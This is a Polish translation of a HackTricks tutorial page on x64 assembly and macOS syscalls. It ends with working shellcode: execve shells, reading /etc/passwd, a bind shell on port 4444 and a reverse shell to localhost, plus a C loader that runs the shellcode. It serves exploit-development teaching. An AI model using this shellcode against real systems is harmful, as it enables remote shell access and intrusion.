# <span class="translation-source-anchor" id="introduction-to-x64"></span>Wprowadzenie do x64

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**Wprowadzenie do x64**

x64, znane również jako x86-64 lub AMD64, to 64-bitowe rozszerzenie architektury zestawu instrukcji x86. Nadal jest powszechnie stosowane w komputerach stacjonarnych i serwerach oraz jest architekturą używaną w komputerach Mac z procesorami Intel; komputery Mac z układami Apple Silicon korzystają natomiast z arm64. Podręczniki architektury firmy Intel opisują rejestry, zestaw instrukcji i tryby pracy podsumowane poniżej. <sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**Rejestry**

x64 rozszerza architekturę x86, oferując **16 rejestrów ogólnego przeznaczenia** oznaczonych jako `rax`, `rbx`, `rcx`, `rdx`, `rbp`, `rsp`, `rsi`, `rdi` oraz od `r8` do `r15`. Każdy z nich może przechowywać wartość **64-bitową** (8-bajtową). Rejestry te mają również podrejestry 32-bitowe, 16-bitowe i 8-bitowe, zapewniające zgodność i służące do określonych zadań.

1. **`rax`** — tradycyjnie używany do przechowywania **wartości zwracanych** przez funkcje.
2. **`rbx`** — często używany jako **rejestr bazowy** w operacjach pamięciowych.
3. **`rcx`** — powszechnie używany jako **licznik pętli**.
4. **`rdx`** — używany w różnych rolach, między innymi w rozszerzonych operacjach arytmetycznych.
5. **`rbp`** — **wskaźnik bazowy** ramki stosu.
6. **`rsp`** — **wskaźnik stosu**, śledzący jego wierzchołek.
7. **`rsi`** i **`rdi`** — używane jako indeksy **źródła** i **celu** w operacjach na ciągach znaków i pamięci.
8. **`r8`**–**`r15`** — dodatkowe rejestry ogólnego przeznaczenia wprowadzone w x64.

### <span class="translation-source-anchor" id="calling-convention"></span>**Konwencja wywołań**

Konwencja wywołań x64 różni się w zależności od systemu operacyjnego. Na przykład:

- **Windows**: pierwsze **cztery parametry** są przekazywane w rejestrach **`rcx`**, **`rdx`**, **`r8`** i **`r9`**. Kolejne parametry są umieszczane na stosie. Wartość zwracana znajduje się w **`rax`**.
- **System V (powszechnie używany w systemach uniksopodobnych)**: pierwsze **sześć parametrów całkowitych lub wskaźnikowych** jest przekazywanych w rejestrach **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`**, i **`r9`**. Wartość zwracana również znajduje się w **`rax`**.

Jeśli funkcja ma więcej niż sześć argumentów, **pozostałe zostaną przekazane na stosie**. **RSP**, czyli wskaźnik stosu, musi być **wyrównany do 16 bajtów**, co oznacza, że wskazywany przez niego adres musi być podzielny przez 16 przed każdym wywołaniem. Oznacza to, że zwykle przed wywołaniem funkcji musimy zadbać o prawidłowe wyrównanie RSP w naszym shellcode. W praktyce jednak wywołania systemowe często działają, nawet jeśli ten wymóg nie jest spełniony.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Konwencja wywołań w Swift

Swift ma własną **konwencję wywołań**, którą można znaleźć w [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)

### <span class="translation-source-anchor" id="common-instructions"></span>**Najczęściej używane instrukcje**

Instrukcje x64 obejmują bogaty zestaw, zachowujący zgodność ze starszymi instrukcjami x86 i wprowadzający nowe.

- **`mov`**: **Przenosi** wartość z jednego **rejestru** lub **miejsca w pamięci** do innego.
  - Przykład: `mov rax, rbx` — przenosi wartość z `rbx` do `rax`.
- **`push`** i **`pop`**: Umieszczają wartości na stosie lub zdejmują je ze **stosu**.
  - Przykład: `push rax` — umieszcza wartość z `rax` na stosie.
  - Przykład: `pop rax` — zdejmuje wartość ze szczytu stosu i zapisuje ją w `rax`.
- **`add`** i **`sub`**: operacje **dodawania** i **odejmowania** .
  - Przykład: `add rax, rcx` — dodaje wartości w `rax` i `rcx`, a wynik zapisuje w `rax`.
- **`mul`** i **`div`**: operacje **mnożenia** i **dzielenia** . Uwaga: instrukcje te mają specyficzne zasady dotyczące użycia operandów.
- **`call`** i **`ret`**: służą do **wywoływania** funkcji i **powracania z nich**.
- **`int`**: służy do wywoływania **przerwania** programowego. Np. `int 0x80` było używane do wywołań systemowych w 32-bitowym systemie Linux x86.
- **`cmp`**: **Porównuje** dwie wartości i ustawia flagi procesora na podstawie wyniku.
  - Przykład: `cmp rax, rdx` — porównuje `rax` z `rdx`.
- **`je`, `jne`, `jl`, `jge`, ...**: instrukcje **skoku warunkowego** , które zmieniają przepływ sterowania na podstawie wyników wcześniejszej instrukcji `cmp` lub testu.
  - Przykład: po instrukcji `cmp rax, rdx`, `je label` — wykonuje skok do `label`, jeśli `rax` jest równe `rdx`.
- **`syscall`**: służy do wykonywania **wywołań systemowych** w niektórych systemach x64 (takich jak współczesne systemy Unix).
- **`sysenter`**: zoptymalizowana instrukcja **wywołania systemowego** na niektórych platformach.

### <span class="translation-source-anchor" id="function-prologue"></span>**Prolog funkcji**

1. **Umieść stary wskaźnik bazowy na stosie**: `push rbp` (zapisuje wskaźnik bazowy wywołującego)
2. **Przenieś bieżący wskaźnik stosu do wskaźnika bazowego**: `mov rbp, rsp` (ustawia nowy wskaźnik bazowy dla bieżącej funkcji)
3. **Przydziel miejsce na stosie na zmienne lokalne**: `sub rsp, <size>` (gdzie `<size>` to liczba potrzebnych bajtów)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Końcowa część funkcji**

1. **Przenieś bieżący wskaźnik bazowy do wskaźnika stosu**: `mov rsp, rbp` (zwalnia miejsce zajmowane przez zmienne lokalne)
2. **Zdejmij stary wskaźnik bazowy ze stosu**: `pop rbp` (przywraca wskaźnik bazowy wywołującego)
3. **Wróć**: `ret` (przekazuje sterowanie z powrotem wywołującemu)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>wywołania systemowe

Istnieją różne klasy wywołań systemowych, możesz [**znaleźć je tutaj**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h):

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

Następnie możesz znaleźć numer każdego wywołania systemowego [**pod tym adresem URL**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master):

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

Aby wywołać funkcję systemową `open` (**5**) z klasy **Unix/BSD** , należy dodać: `0x2000000`

Numer wywołania systemowego funkcji open to zatem `0x2000005`

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode’y

Kompilowanie:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

Wyodrębnianie bajtów:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>Kod C do testowania kodu powłoki</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>Powłoka

Poniższe minimalne przykłady wywołują `execve` zgodnie z konwencją wywołań systemowych macOS x86-64:

Implementację dla ARM64 i jej pierwotny kod powłoki znajdziesz na stronie [Podstawy asemblera ARM64](arm64-basic-assembly.md#shell).

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Odczyt za pomocą cat

Celem jest wykonanie `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`, więc drugi argument (x1) jest tablicą parametrów (w pamięci oznacza to stos adresów).

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>Wywołanie polecenia za pomocą sh

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Powłoka wiążąca

Powłoka wiążąca z [https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) na **porcie 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Powłoka zwrotna

Powłoka zwrotna z [https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html). Powłoka zwrotna do **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Intel — podręczniki dla programistów dotyczące architektur Intel 64 i IA-32](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm — kod powłoki wiążącej dla macOS TCP 4444 (bez znaków null)](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm — kod powłoki zwrotnej dla macOS 127.0.0.1:4444](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
